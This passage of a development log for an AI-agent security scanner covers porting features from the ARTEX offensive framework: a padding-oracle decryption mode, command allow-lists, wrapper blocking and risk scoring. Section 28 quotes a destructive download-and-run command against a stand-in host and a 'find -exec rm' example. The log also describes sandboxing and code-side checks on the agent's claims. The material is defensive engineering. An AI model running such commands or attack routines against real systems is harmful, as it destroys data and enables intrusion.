**Deliberately not taken:** mitmproxy recording traffic as shared evidence — secai already has `requests.log`/
`responses.jsonl` doing the equivalent job, at a much smaller scale (one disposable target, not multi-task/
multi-company infrastructure); the planner/worker loop with many parallel goroutines for many tasks at once —
outside the scope of one `secai scan` run against one target; ARTEX's entire commercialized UI/MCP/skills layer.

## 25. ARTEX, round two: a real dual graph + extending chaining to mass_assignment/cross_identity_write, 2026-11-28

The user asked to go further than §24 ("do everything from ARTEX on a new branch, consider merging later"), and
said explicitly not to limit ourselves to the old README/md because the direction may change — recorded here so
it is not forgotten why some things are STILL not taken, not because they were forgotten but for specific
technical reasons (figures below), so that a later review is faster.

**Added (branch `feat/module5-attack-chain-credential-reuse`, not merged):**
- `secai/exploration_graph.py`: a real dual graph, not just flat data. It differs from ARTEX at the core: the
  ARTEX graph is built node by node by the AGENT itself via tool calls; the secai graph is rebuilt by CODE AFTER
  the scan finishes, from independently verified data (`http.oracle_results`, `report.coverage`,
  `report.findings` — all already passed through `scan_gate`/`keep_cited`) — exactly the "code decides, not the
  model" discipline the oracles already apply, just applied further to a new kind of output. Rendered as Mermaid
  in `report.scan_markdown` (new section "## Exploration graph"), following the same convention as the existing
  `dfd_mermaid` (module 3). 9 tests (`tests/test_exploration_graph.py`).
- Extended `chained_from`/`artifact` to `mass_assignment` and `cross_identity_write`: the reuse mechanism here
  differs from JWT — it is not minting a new token, but the identity that HAS BEEN ELEVATED (an existing seeded
  account the agent could already log into) can be reused for later requests, for free (the cookie jar already
  holds it). A 1-line prompt change + 4 lines of code per oracle, without touching the confirmation logic.
  Extended tests in `tests/test_oracles.py`.

**Revising the "deliberately not done" decision above (2026-11-28, same day, after the user made clear they
wanted the architecture too, not just the narrow idea):** full Vaudenay-style decryption/forgery for
`padding_oracle` **has been done** (`secai/oracles.py`: `_vaudenay_decrypt_block`/`_vaudenay_decrypt`/
`_vaudenay_forge`, the public algorithm from Vaudenay 2002 "Security Flaws Induced by CBC Padding", not taken
from ARTEX or any repo — no oracle in ARTEX does this, Artex itself does not describe it either; this is a
self-extension of the existing oracle in the direction of the "reusable artifact" idea). The request-cost
reasoning recorded in the earlier version (~128/byte × 16 bytes/block × n blocks) is still correct in its
numbers, but the solution is **an explicit opt-in flag + a separate budget
(`full_decrypt`/`forge_plaintext`/`max_oracle_requests`, default 4096, cap 20000)**, not drawn from the whole
scan's default budget unless the agent/user actively asks for it — this does not break the "hard limits"
principle, it just makes that limit explicit at exactly the expensive place. Running out of budget midway
returns the part actually decrypted (the suffix, without guessing the missing beginning) rather than reporting
something wrong; a forgery that runs out of budget returns nothing rather than a wrong value (each block depends
on the block after it, it cannot be "partly correct"). 19 tests (`tests/test_padding_oracle_vaudenay.py`), using
a keyed XOR block cipher as a stand-in to test the algorithm (the algorithm inherently does not need to know the
real cipher — that is exactly why the attack works — so real AES is not needed to check the code is correct).

**A retester for module 5b has also been done** (`secai/retester.py`, `secai scan --agent --fixed FIXED_DIR`): the
idea comes from ARTEX's `retester` role (re-run a finding, record Still reproducible/Fixed/Cannot confirm) - not
its mechanism (not read closely enough to know exactly how it does it); the rewrite here resends exactly the
request CHAIN a finding cited (not just the last request — most secai findings prove that a WRITE took effect,
so both the write and the read must be redone on the new target, since the old target never saw the original
write), in order, with the exact original method/body/form-encoding/cookie-override/raw-bytes
(`TargetHTTP.record` now also keeps `as_form`/`cookie`/`raw`/`content_type` on each spec, which it did not
before — a small fix, no change in behavior for existing tests), against a BRAND-NEW isolated box instance of
the patched version, then checks whether `evidence_quote` still appears. **Stated limitation:** only findings
with a non-empty `evidence_quote` can be retested; a finding confirmed only by an oracle with no quote
(run_oracle itself states "no quote needed") is marked `cannot_confirm` with a reason, not guessed — re-running
the exact original oracle call needs all the per-oracle parameters (field/marker/claims/cookie_name...), which are
currently not stored anywhere, left for a later round if needed. Measured for real through Docker with the
existing `samples/vuln_shop`/`vuln_shop_fixed` pair: a patched mass_assignment finding (V16, field allowlist) →
`fixed`; a finding unrelated to that patch → `still_reproducible`; a finding with no quote → `cannot_confirm`
with the correct reason; an unconfirmed lead → left untouched. 1 real Docker test (`tests/test_retester.py`).
**Not yet measured with a real agent** (the current test builds requests by hand, it has not run
`secai scan --agent --fixed` end to end through the CLI with a real model).

**Planner/worker role split + a durable todolist have also been done** (`secai scan --agent --planner`, opt-in -
the default single-continuous-loop `--agent` path, measured with real progress in round three, is kept
unchanged) - the part of the architecture closest to the "multi-step attack" idea the user wanted from the start
of this conversation. It differs from ARTEX in scale: one process, one shared `TargetHTTP`, planner and workers
called sequentially (not many parallel goroutines across many tasks), the todolist is a Python list kept by CODE
(not restated by the planner each round, avoiding drift between what the planner says and what was actually
done). The planner is a direct `structured()` call, with no tools - each round it reads the attack-surface map +
every fact/finding/coverage so far + the running todolist, and returns 0-4 new intents or `done=true`; each
intent is assigned to a worker (a tool loop with its own limits, reusing EXACTLY `run_oracle`/`http_request` and
also the proof discipline of `AGENT_SCAN_SYSTEM` - split out into a shared `PROOF_DISCIPLINE` constant, not
copied, so the two prompts do not drift apart). The budget is shared using exactly the mechanism that already
existed for `secai all --agent` (`Budget`/`BudgetExhausted`, not a new mechanism).

**Found while writing tests, fixed right away:** a stuck worker (out of steps/identical repeated calls beyond the
allowed count without submitting) raises `AgentError` (an `LLMError`) itself - before the fix, this error would
CRASH THE ENTIRE scan, losing all the results of every worker that had already finished. Now `LLMError` is
caught around each worker, further dispatch stops instead of crashing, and the stuck intent stays `pending` in
the todolist (honest, not hidden).

5 real Docker tests (`tests/test_agent_scan_planned.py`), a scripted LLM for both the planner call and the worker
conversation, running for real against `samples/vuln_shop`: dispatch 1 intent → findings merged correctly → stop
when the planner reports done; a worker that finds nothing still records clean coverage (not read as "not
looked at"); the request budget running out mid-round → the next round is not dispatched, no crash, "stopped
early" recorded in the report; + 1 markdown-rendering test that needs no Docker.
**Not yet measured with a real model** - the question of whether planner/worker actually searches deeper/more
than a single continuous loop remains open; this is a real research question, not a missing technical detail.

**Still deliberately NOT done, with reasons, not forgotten:**
- **Noise governor / low-and-slow pacing**: ARTEX's purpose is to evade the WAF/rate-limit of SOMEONE ELSE'S
  SYSTEM in a real engagement. secai's target is always an app secai itself builds in an isolated box, with no
  WAF to evade and no one to avoid detection by — this would be an evasion tool with no legitimate purpose in
  this context, not a missing feature.
- **Human-approval gate via UI, dial-time pinning (later adopted for custom LLM provider base URLs only, 2026-12-07, see §31), ScopeSentry sync, MCP/browser extension/notify channel**:
  all assume a long-running server handling many tasks/many companies with a real UI; secai is a CLI run once
  against one target. There is nowhere for these mechanisms to attach without building a whole new server
  layer — outside the scope of one research round.
- **`RSI.md`'s Loop C (prompt self-improvement)**: secai does not yet have a held-out benchmark loop separate
  from live runs to satisfy the "live tasks only propose, only the benchmark may approve" condition that
  document requires — not enough measurement infrastructure to do it safely, not a lack of will.
- **Nonce-tagged untrusted-output boundary (ARTEX's ADR-001)**: secai already has `wrap_artifact`
  (`secai/llm.py`) neutralizing EVERY `<artifact`/`</artifact` string appearing in untrusted content via regex
  (inserting a zero-width character, `_ARTIFACT_TAG`), not relying only on the model recognizing a random nonce
  — this is an implementation of the SAME idea (data/instruction boundary) that is stricter than a nonce (the
  structure cannot be forged, does not depend on whether the model "remembers" the right nonce). Nothing to add.

## 26. secai moves to AGPL-3.0, first port of REAL CODE from ARTEX: `secai/argv_rules.py`, 2026-11-29

The user wanted to "gradually copy all of Artex" — beyond what the previous licensing allowed (ARTEX is
AGPL-3.0, and secai BEFORE THIS DATE had no license at all — by default all rights reserved by the author,
meaning that porting real code, even rewritten from Go to Python, is still a derivative work and there was no
legal basis to do it). Stopped to ask explicitly (not deciding something hard to reverse on our own), explained
what AGPL-3.0 means (network copyleft: anyone who runs secai as a network service must also be given the full
source code) and its real consequences (no impact if there is no plan to commercialize/close it). The user
confirmed no commercialization → added `LICENSE` (the official AGPL-3.0 text, Copyright (C) 2026
DuyPhuc-hust). From here on, porting real CODE/logic from ARTEX is lawful; everything taken before this date
(§24-25) keeps its "idea only, rewritten from scratch" status, not reversed.

**Ported:** `secai/argv_rules.py` ← ARTEX's `intercept/argv.go` (ARTEX itself notes "a port of cyberstrike's
BashArity" — i.e. this is the third successive port of the same algorithm, across 3 projects). Mechanism: derive
the "argv-prefix" (program + subcommand) of ONE simple, literal, unexpanded Bash command — rejecting every other
shape (list, pipeline, subshell, background, redirect, prefix variable assignment, wrapper program, every kind of
expansion/substitution) — so that `ls -la` matches the rule `["ls"]` but `ls; rm -rf /` does not, even though it
starts with "ls". ARTEX uses a real Bash AST parser (`mvdan.cc/sh/v3/syntax`, Go); Python has no equivalently
mature library, so it was rewritten as a hand-written character scanner — **more conservative when unsure**
(rejecting instead of guessing), stated explicitly in the file's docstring ("Known divergences from ARTEX")
instead of implicitly claiming 100% equivalence.

**Checked against ARTEX's own specification**, not self-invented tests: translated the entire
`intercept/argv_test.go` verbatim (arity table, accept/reject cases, background, redirect, prefix variable
assignment, wrapper, "parse-error-is-no-match-not-an-error", rule matching, pattern checks) into
`tests/test_argv_rules.py` — 92 cases, **passing on the first write** because the Go logic was traced by hand
before typing the Python, not guessed and then fixed.

**What it is used for:** wired into secai's `--shell` (`secai scan --agent --shell --shell-allow '["cat"]' ...`) —
a SECOND INDEPENDENT restriction layer inside the sandbox, alongside (not replacing) the existing `--internal`/
cap-dropped/read-only container boundary. Without `--shell-allow` set, behavior is identical to before — it only
NARROWS permissions, never WIDENS them. 4 new tests that need no Docker (mocking `run_bounded`), confirming a
command is blocked BEFORE it reaches real execution.

Full suite green after the license change + module addition: 1263 passed (fast) + 19 passed (Docker) — no
regression in any pre-existing test.

**The part NOT YET ported** of the same system (for a later round, not forgotten): `intercept/argv_compound.go`
(1156 lines) — the three-level allow/deny/ask model and checking deny/ask rules inside EACH subcommand of a
compound command (pipeline, list, wrappers such as `find -exec`/`xargs`). secai currently only has a single allow
(match means allow, no match means reject entirely) — simpler but SAFER in the conservative direction (rejects
more, never lets something through by mistake), in the spirit of the "Known divergences" recorded above.

**Second port, same day: `secai/finding_fingerprint.py` ← `agent/finding_fingerprint.go`.** The idea (a
deterministic SHA-256 fingerprint from 3 axes, empty when ambiguous) is kept, but ARTEX's regex machinery for
extracting from free text is NOT ported — secai's `ScanFinding` already has `cwe`/`entry_point` as structured
fields, and re-porting regexes to reconstruct what already exists only adds risk, not value. Only the regex hint
for the parameter is kept (the 3rd axis, which has no dedicated field yet). Used by the new CLI command
`secai scan-diff OLD.json NEW.json` (comparing two different scans over time, no LLM needed, like the existing
`threats-diff`). 7 tests, also checking that `diff_scan_reports` classifies into the 4 groups correctly.

**Third port, same day: `secai/risk_score.py` ← `intercept/risk.go`.** Deterministic (no model) risk scoring for
ONE Bash command about to run — accumulated from regex signals (destructive, permission change, secret read,
exfiltration, reverse shell, network scanner, file write). ARTEX uses it to rank requests awaiting human
approval; secai has no approval queue (the agent runs unsupervised in a sandbox that already has a budget), so it
was re-ported as a SECOND INDEPENDENT signal for `--shell`, next to `--shell-allow` (the allow-list judges shape,
the risk score judges content). Only the Bash branch is ported — ARTEX also scores Write/Edit/WebFetch/MCP
because its tool set is wider; each secai tool is already gated in its own suitable way, and only
`run_in_target` runs a string written by the agent verbatim, so only that branch is worth porting. The risk score
is always reported back to the model (free transparency); only `--shell-max-risk` (opt-in) actually blocks. 38
tests translated from `intercept/risk_test.go` (the Bash/shell_send branch) — all passing on the first run, + 2
new wiring tests.

Full suite green after all 3 ports of the day: 1309 passed (fast) + 19 passed (Docker, all).

**Fourth port, same day: `DiscoveryArtifact` ← `agent/discovery_gate.go` — the FIRST time a port closed a gap
secai had no way to block before** (the 3 previous ports only added new capabilities or supplementary signals).
In agent mode discovering the attack surface itself (no `--review`), if the agent concludes "all routes have been
probed" after a few guessed paths all return 404, NOTHING in the current pipeline catches that overreaching
conclusion — `enforce_entry_point_coverage` only ensures routes in the KNOWN MAP are mentioned, useless when that
map was invented by the agent itself. ARTEX requires 5 pieces of evidence (a real wordlist of ≥50 entries, nested
paths, parameters tried, a method matrix, reading static docs/JS) before the route space may be declared
exhausted. ARTEX's multi-task host-matching machinery is NOT ported (one `secai scan` always has only one target).
Wired into ALL THREE pipelines (`keep_traceable`, `agent_scan`, `agent_scan_planned`) with the same kind of demote
that already exists (`keep_coverage_cited`), plus a prompt-teaching paragraph — without the teaching paragraph,
the gate would never trigger because the agent does not know this risk_area concept exists. 15 new tests.

**A recorded limitation, not a new finding:** `agent_scan_planned`'s PLANNER currently assumes a map always
exists, and has no self-discovery guidance like `agent_scan` (the single loop) has — this gap existed BEFORE
today's change (the planner/worker architecture itself does not yet support self-discovery), it was not caused
by DiscoveryArtifact.

## 27. Fifth port in the same batch: exploitation capability ledger (`secai/capability_ledger.py`) ← `agent/capability.go`, 2026-11-29

After surveying `intercept/argv_compound.go` (the three-level allow/deny/ask model, recorded in §26 as kept for a
later round because it is too large relative to the immediate added value) and `agent/capability.go` (244
lines), `capability.go` was chosen to port first: it is the part CLOSEST to what the user originally asked for
("copy the whole system architecture") while still compact enough to do in one round — an "exploitation
capability ledger" that helps the planner remember what privileges it has CAPTURED on the target (e.g. "can read
other people's orders") and which directions have been PROVEN to be dead ends, instead of re-probing from scratch
each round or retrying a direction already known to be useless.

**Deliberate differences from ARTEX, not shortcomings:** ARTEX lets the AGENT itself call the
`record_capability` tool and itself confirm the "held" (captured) status with SELF-WRITTEN evidence/confidence
text — the agent is the only source of truth for its own ledger. secai does NOT let the model confirm facts
itself anywhere else in this project (`scan_gate`, `keep_cited`, the entire design of `run_oracle`), so the same
holds here: a capability is only recorded as "held, verified=True" when THE ORCHESTRATOR ITSELF
(`agent_scan_planned`, not the planner or a worker) sees that the oracle layer has CONFIRMED the finding that
proves it — `Intent.gains` is only a planning annotation by the planner, not a self-claim to be trusted
immediately. CLOSING a capability (status=closed, proven to be a dead end) is still left to the planner — this is
a judgment over facts already in the round, not a new factual claim, so it does not need to go through the
oracle layer.

**Not ported:** the "required" status (ARTEX records a separate row for "needs X for goal Y", useful for a
long-running multi-task campaign — secai's planner already naturally expresses that each round via `consumes`,
with no need for a separate long-lived row that would then go stale). ARTEX's strict/shadow mechanism blocks a
TOOL CALL; secai's planner has no tools at all (it only outputs structured JSON), so the equivalent here is
whether an INTENT is DISPATCHED or not — by default (shadow) it still runs, with a warning written to the
todolist; `--capability-strict` (or `SECAI_CAPABILITY_STRICT=1`) skips it entirely.

Tests: 11 pure tests (`tests/test_capability_ledger.py`, no Docker needed) + 3 real Docker tests in
`tests/test_agent_scan_planned.py` (a capability is only recorded after a REAL `run_oracle` call confirms an IDOR
on samples/vuln_shop via `cross_identity_read`; closing a capability then consuming it in both shadow/strict
modes) + 1 markdown test. Full suite green: 1336 passed/1 skipped (fast) + full Docker (see
docs/changelog.md). Nothing measured yet (not run with a real model) — like every previous port in this batch.

## 28. `intercept/argv_compound.go` — not ported verbatim, but a real gap was found and patched in `argv_rules.py`, 2026-11-29

The user confirmed continuing ("do it all") after seeing the round-7 summary, in which `argv_compound.go` (1156
lines) was the ONLY remaining candidate. Read the whole file carefully before deciding how to port it — not
porting 1156 lines verbatim, for clear architectural reasons, not reluctance: `argv_compound.go` exists to serve
ARTEX's DEFAULT-ALLOW policy model (allow unless a deny/ask rule matches, even when a dangerous command is BURIED
inside a wrapper such as `bash -c`/`env`/`find -exec`) — it MUST "see through" wrappers to catch what would
otherwise slip by. secai's `--shell-allow` is the OPPOSITE: default BLOCK, only letting through on an EXACT match
of a simple prefix, every other shape rejected outright — this model does NOT NEED AST-walking machinery to be
safe.

But the careful reading revealed that `argv_rules.py` (ported last week) still had ONE REAL GAP: `_WRAPPERS` (the
list of programs rejected outright because they "run their own argv as another command") had only 5 names
(`command`/`builtin`/`env`/`exec`/`eval`) — missing `bash`/`sh`/`zsh`/... and a set of process-control utilities
(`sudo`, `timeout`, `nice`, `flock`, `xargs`, ...). Concrete consequence: `--shell-allow '["bash"]'` (an entirely
reasonable entry — the user wants to let the agent run one-line scripts) would match
`bash -c "rm -rf /; curl evil.example/x | sh"` because `argv_prefix()` only looks as far as `["bash"]` (arity 1,
"bash" is not in the ARGV_ARITY table) — the ENTIRE payload runs through, with no further checks. The same gap
occurs with `find -exec`: `find /tmp -exec rm -rf /important \;` needs no `{}` and contains no metacharacter at
all, so it is not blocked by the existing metachar scan — if `find` is allow-listed (already present in the
default ARGV_ARITY because it is a useful recon tool), the `rm -rf` command really runs.

**How it was patched, NOT by porting ARTEX's mechanism:** ARTEX solves it by unwrapping and then re-checking the
inner command against the SAME rules — but secai has no "inner rules" to re-check against in a flat allow-list.
The right approach for secai's architecture is: extend `_WRAPPERS` to reject OUTRIGHT all the programs that
ARTEX's `wrapperSpecs`/`isShellWrapper` recognize as "running a wrapped command via argv or a `-c`/`-S` string"
— the same treatment the 5 old names already had, not unwrap-then-conditionally-allow. `find` is NOT put into
`_WRAPPERS` (it can still be allow-listed normally) — only its 4 flags `-exec`/`-execdir`/`-ok`/`-okdir` are
blocked, just as ARTEX's `findExecMatches` also handles `find` separately instead of lumping it into the general
`wrapperSpecs`.

24 new programs in `_WRAPPERS`: `sh`/`bash`/`zsh`/`dash`/`ksh`/`fish` (shell -c), `sudo`/`doas` (privilege
elevation), `timeout`/`nice`/`nohup`/`ionice`/`taskset`/`chrt`/`setsid`/`stdbuf`/`watch` (process-control),
`flock`/`parallel`/`xargs`/`strace`/`ltrace`/`chroot`/`busybox` (other argv relays). 33 new tests
(`tests/test_argv_rules.py`): rejecting all 24 new programs, a specific regression test confirming
`bash -c "rm -rf /..."` no longer matches `["bash"]` (the gap is closed), 5 `find -exec` family cases blocked, 3
plain `find` cases (no `-exec`) still running normally. Full suite green (see docs/changelog.md).

**Methodological lesson:** "do it all" does not mean copying every line of code verbatim — the real value of
`argv_compound.go` is not in the AST-walking machinery (which does not fit secai's architecture), but in the LIST
of programs it has identified as dangerous when used as wrappers. Separating the "core idea" from the "specific
mechanism" and then applying the right mechanism to the target architecture is the correct way to port, not
hand-translating 1156 lines for an entirely different policy model.

## 29. Survey of ARTEX's entire remaining 113K lines (27/29 packages never touched before), 2026-11-29

After §28, the user asked directly: "has the whole architecture of how it works been copied yet" — the honest
answer was NO: 5 ports + a few earlier ideas had only touched 2 of 29 packages (`agent/`, `intercept/`), less
than 1% of ARTEX's 113,223 lines of Go (excluding tests). Told the user this figure directly instead of letting
them think it was "done", then asked whether they wanted the rest surveyed — they chose "survey everything".

**Method:** ran 4 forks in parallel (each fork cloned ARTEX onto its own machine and actually read it — not just
guessing from file/package names, as nearly went wrong once before with `capability.go`), splitting the
remaining 27 packages evenly:
- Fork A: `db/` (69 files, the whole schema.sql)
- Fork B: the rest of `agent/` + all of `traffic/` (92 files)
- Fork C: `server/` (111 files) + the rest of `intercept/`/`guard/`/`egress/` (135 files)
- Fork D: the 16 remaining small packages (notify, chatbridge, sidequestion, mcphttp, llmpool, llmrec, config, report,
  evidence, enrich, knowledge, archivestore, hardening, skills, cmd, web, extension) + every doc/*.md not yet read

**Main conclusion, ~95% of the codebase: confirmed NOT applicable, with a clear architectural reason for each
part** — not "lazy surveying", but because ARTEX is a long-running SERVICE with many operators and many targets
at once (an HTTP API of ~270 routes, multi-tenant Postgres, a human-approval queue, an operator alert channel, a
MITM proxy capturing arbitrary traffic, a browser extension), while secai is always ONE scan, ONE target in a
sandbox, unsupervised, with a hard budget. For details see each fork's original report (summarized in the
conversation); notably: `intercept/intercept.go` (999 lines, the "Judge" — the real allow/deny/ask machinery)
turned out to be only a coordination layer around ONE HUMAN-APPROVAL QUEUE, while the "ingredients" it uses
(argv, risk score) were already ported in §26-27; `server/engine.go`'s "quiet mode" (skipping redundant planning
rounds) only solves a problem of MANY WORKERS RUNNING IN PARALLEL — `agent_scan_planned` is sequential, it has no
such problem to solve.

**5 small ideas, clearly bounded, genuinely worth taking** (idea-only — no Go code translatable 1:1 like
argv.go/risk.go/finding_fingerprint.go before):

1. `db/schema.sql`'s `coverage_ledger` outcome "reported" (the `UNIQUE(task_id, surface, risk_area)` key makes
   the planner not retry a risk area that already has a finding, the same way it does not retry a risk area
   already "clean"). secai has no DB to enforce this via schema, and adding a new CoverageOutcome would
   CONTRADICT an existing rule ("a risk area that already has a finding needs no separate coverage row" — see
   `WorkerResult`'s docstring) — so the right fix is ADDING TO THE PROMPT of `PLANNER_SYSTEM`, the same kind of
   "don't repeat" guidance it already has.
2. `agent/bbot_ingest.go`'s discipline (only typed/validated fields may be acted on; free text is always inert
   data) — re-checking in this spirit found that `secai/external_scanners.py`'s `run_scanner` was the ONLY TOOL
   in the whole project returning raw JSON without going through `wrap_artifact` (every other tool —
   http_request, run_oracle, file reading — already passes this trust boundary). Patched by wrapping it like
   everywhere else.
3. `agent/tools.go`'s `addFinding` dedup (judged by the LLM itself) — secai already has deterministic
   identification for exactly this question (`finding_fingerprint.py`, previously only wired into the
   `scan-diff` command comparing 2 DIFFERENT SCANS) — applied additionally to the only place within ONE scan
   that did not yet use it: 2 different intents that happen to rediscover the same bug no longer duplicate the
   report under 2 different ids.
4. `agent/terminalreason.go`'s ~10 reasons a worker ends (out of turns/timeout/model error/hook block/...) —
   reduced to exactly the 1 distinction that still matters for a SEQUENTIAL, non-concurrent loop:
   `BudgetExhausted` (the shared budget is genuinely exhausted, stop everything) differs from every other
   `LLMError` (one worker stuck, skip it, continue with the next intent instead of crashing the rest of the scan
   — the budget has been charged correctly either way).
5. `llmpool` (health.go's circuit breaker + pool.go's ordered failover chain) — ported as
   `secai/llm_pool.py`, see the module's own docstring for details of which parts were/were not ported. The
   motivation is a REAL problem already encountered: a single key running out of quota midway, with nothing to
   switch to (recorded twice in the project memory). Opt-in via `SECAI_LLM_FALLBACK`/`--llm-fallback`; if not
   set, nothing changes at all.

**Beyond the 5 ideas above, the user separately requested 2 more things** (not gaps that were found, but a
decision to expand scope): MCP support and graduated PoE.

**MCP tool support (`secai/mcp_client.py`) ← the `mcphttp` package.** This is a genuinely NEW CAPABILITY, not a
gap fix — every other `--agent` tool is confined to ONE sandbox container; an MCP server is configured by the
operator and called over the open network, the first time the scope of operation extends outside the sandbox.
Ported exactly the wire protocol (JSON-RPC 2.0 over HTTP POST, the `initialize` handshake, `tools/list`,
`tools/call`, the `Mcp-Session-Id` header, the `mcp__<server>__<tool>` naming), NOT ported: the old pre-2025 SSE
transport (only Streamable HTTP, the current version), DNS-at-dial-time protection (ARTEX's
`PinnedDialer`/`blockInternalDial`; still true after 2026-12-07: `secai/network_guard.py`, §31, pins only LLM provider base URLs, not MCP servers — reusing the `check_base_url` that already exists for `--base-url`, keeping
the same level secai has accepted elsewhere instead of inventing a stricter standard just for MCP), and the "ask
the user" layer (secai's `--agent` already runs unsupervised; the `--mcp-servers` flag itself, naming specific
servers in advance, is the operator's consent). Opt-in via `--mcp-servers`/`SECAI_MCP_SERVERS`; if not set, there
are no MCP tools at all. Every tool result still goes through `wrap_artifact` like every other tool.

Tests: 10 pure tests (`tests/test_mcp_client.py`, a real local fake HTTP server — not a real MCP server but a
real HTTP round-trip) + 8 tests validating `parse_mcp_servers` (`tests/test_settings.py`) + 1 real Docker test
(`tests/test_agent.py` — the agent calls an MCP tool through the normal tool-call path, result wrapped
correctly).

**Graduated PoE** (`ScanFinding.poe_level`/`poe_rationale`/`poe_note`) ← ARTEX's PoE scale
(`agent/finding_workflow.go`, `report/quality.go`'s `Quality.PoE`). Keeps the MEANING of the 0-4 scale (0 = not
assessed; 1 = error/timing/response difference; 2 = structural manipulation; 3 = real data extracted; 4 = severe
impact). NOT ported: ARTEX's 5-state `VerificationStatus` and `update_finding_report` workflow (the model
self-declares poe_level and then another tool/person verifies it later) — secai already has exactly ONE "is it
real or not" axis (`ScanFinding.status: exploited|hypothesis`, set by CODE from an oracle confirm or
`quote_verified`, never by the model), so that SAME axis is reused as the condition: `keep_poe_honest()` (new,
`secai/dynamic_scan.py`) caps `poe_level` at 2 unless `status == "exploited"`, regardless of what the model
declares, with the reason recorded in `poe_note` — exactly the "code decides, not the model" discipline that
`f.oracle`/`f.status` already applied, not a new verification workflow. ARTEX's `Counterevidence` is not
duplicated — secai's `ScanFinding.counterevidence` already existed and covers that exact idea.

Wired into all 3 report-finalization paths (`dynamic_scan.py`'s `keep_traceable` for non-agent scans,
`agent_scan`, `agent_scan_planned`), right after `keep_coverage_consistent`/`keep_secure_entry_points_consistent`
— exactly when `status` has been finalized, regardless of how it was confirmed (an oracle in agent mode, or
`quote_verified` in the deterministic path). Added a short teaching paragraph to `PROOF_DISCIPLINE` (agent mode)
and `JUDGE_SYSTEM` (non-agent path) so the model actually declares this field, not relying only on the schema
description. The markdown report adds a "PoE" column to the summary table and a detail line + rationale/note
when present.

Tests: 7 tests for `keep_poe_honest` (cap when not confirmed, unchanged when confirmed, levels ≤2 untouched,
clamping out-of-range values, confirming it is wired at the right place in keep_traceable/agent_scan/
agent_scan_planned) + 2 markdown-rendering tests (`tests/test_dynamic_scan.py`).

Tests, suite, commit: see docs/changelog.md (2026-11-29).

## 30. "Find more vulnerabilities": parallel workers, a larger default budget for the planner, comparing ARTEX's confirmation technique, 2026-11-29

After clarifying back and forth ("ARTEX's architecture" ≠ what helps find more vulnerabilities — see the
conversation), the user settled on the real goal: INCREASE secai's VULNERABILITY-FINDING ABILITY, choosing 3
directions: workers running in parallel (like ARTEX), a larger budget/time, and additionally comparing ARTEX's
confirmation technique.

**1. Workers running in parallel** (`secai/agents.py`'s `agent_scan_planned`, new parameter
`max_concurrent_workers`/`--worker-concurrency N`, idea from `server/engine.go`'s multi-worker-goroutine engine).
Default N=1 (identical to before, sequential); N>1 lets up to N intents in the same round run on their own
THREADS at the same time, exploring more directions within the same wall-clock budget. MERGING the results
(dedup, coverage, capability ledger, todolist) always runs on the MAIN THREAD, one worker at a time, as soon as
it finishes (`as_completed`) — so none of secai's bookkeeping mechanisms need a lock.

**A mandatory prerequisite done first** (secai had never been multi-threaded before): reviewed every shared
object a worker might touch, adding locks where missing — `Budget` (`secai/agent.py`, a lock around
`charge`/`remaining`, which were an unsafe read-modify-write under the GIL), `LLM`/`OpenAICompatLLM`'s `usage`
dict (`secai/llm.py`, `secai/providers.py`), `CircuitBreaker` (`secai/llm_pool.py`). `TargetHTTP` was ALREADY
safe beforehand (built for the `race_condition` oracle, which itself already sends requests in parallel). One
ACCEPTABLE imprecision, documented in the docstring: each worker "snapshots" the remaining budget when IT starts,
so N workers starting almost simultaneously may together overshoot by at most (N-1) × `--worker-max-steps`
before the next round sees the true balance — a small, acceptable lag on a resource limit, not a safety
boundary.

Tests: 2 real Docker tests — one proving real time OVERLAP (each worker sleeps 1s, matched against EACH intent's
own sleep time window rather than measuring the whole function's total time, since that time also includes
unrelated Docker container start-up/clean-up overhead — a lesson learned after 3 failed runs from measuring in
the wrong place), one proving dedup is still correct when 2 workers finish almost simultaneously (using REAL
request ids read back from history instead of hardcoding them, since which worker gets which id is a race not
determined in advance). Plus 1 load test
(`test_budget_charge_is_safe_under_concurrent_worker_threads`, `tests/test_agent.py`).

**2. A larger default budget for `--planner`** (`secai/cli.py`): `--max-steps`/`--agent-timeout` now have their
OWN defaults for `scan --agent --planner` (200 steps / 3600s, instead of the single loop's 30 steps / 1800s) when
the user does not pass them by hand — because the planner splits THAT SAME SHARED STEP COUNT between itself and
EVERY worker, so the old default (sized for a single continuous loop) was only enough for 1-2 workers to use up
their `--worker-max-steps` share before running dry — far from reaching the real potential of
`--planner-rounds`/`--intents-per-round`. How: change the argparse default to `None`, then RIGHT AFTER parse_args
choose: if still `None` (meaning the user did not type it), use the large default when running `scan --planner`,
the old default otherwise — a value the user typed by hand (even one equal to the old default) is never
overridden. `--planner-rounds` (6→10) and `--worker-max-steps` (12→15) were also raised. 4 new tests
(`tests/test_cli.py`, the project's first CLI test file) confirm both modes + the case where a hand-typed value is
not overridden.

**3. Comparing ARTEX's vulnerability-confirmation technique with `secai/oracles.py`** — looked specifically for
whether ARTEX has any function that ITSELF SENDS a payload+control and then ITSELF COMPARES the real results
(like secai's `cross_identity_read`, `sql_boolean`). IT DOES NOT. `server/finding_verification.go`'s
`assessFindingVerification` (the closest thing ARTEX has) only checks: (a) the AGENT has itself labeled some
earlier traffic as baseline/proof/verification/supporting (judging for itself what counts as a valid
comparison), (b) the agent self-declares `poe_level >= 3`, (c) a quote the agent gives appears verbatim in
traffic the agent itself chose. There is no code in ARTEX that itself sends a payload+control pair and then
judges on its own — every "confirmation" relies on the agent's SELF-DECLARATION that it checked correctly. This
is the ONLY place where the comparison goes the other way: secai's oracle layer is already STRICTER than ARTEX's
own confirmation mechanism, precisely for the kind of vulnerability hardest to prove with a single quote
(IDOR/authorization bypass/every comparison-type CWE) — nothing further to port here, and no need to port.

Full suite green after all 3 items: see docs/changelog.md (2026-11-29).

## 31. Eleventh research round: BaaRai/ARTEX, read directly (2026-12-07)

ARTEX (originally `Autumn-27/ARTEX`, deleted by its author 2026-10-08 after an FBI FLASH advisory
(FLASH-20261113-001, ic3.gov) reported real-world weaponization by threat actors) is now continued
as `BaaRai/ARTEX` (AGPL-3.0, Go, cloned read-only at commit `b84e669`, 2026-12-06 - not run, per the
standing rule for every project in this document). Many secondary sources about ARTEX disagreed on
star counts, repository location and provenance (content-farm-style sites); only the FBI advisory and
the cloned repo's own `LICENSE`/docs were treated as primary.

**Architecture read directly from `docs/ARCHITECTURE.md` and `docs/SANDBOX.md`:** a dual-graph design
(a shared **asset graph** - what exists - linked by anchors to a per-task **exploration graph** - what
was tried, with what result, and why), N worker goroutines claiming intents from a planner without
knowing each other directly (coordination through the shared graph, not messages); a privileged panel
process never executes agent commands itself, delegating to a disposable, non-root, read-only,
`--cap-drop ALL` per-task worker container with no Docker-socket access, each on its own `--internal`
